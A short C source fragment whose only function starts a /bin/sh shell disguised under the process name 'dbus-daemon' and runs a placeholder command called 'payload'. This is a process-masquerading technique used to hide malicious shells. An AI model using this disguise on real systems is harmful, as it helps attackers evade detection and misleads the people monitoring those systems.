#include <unistd.h>
void run(void) { execlp("/bin/sh", "dbus-daemon", "-c", "payload", 0); }
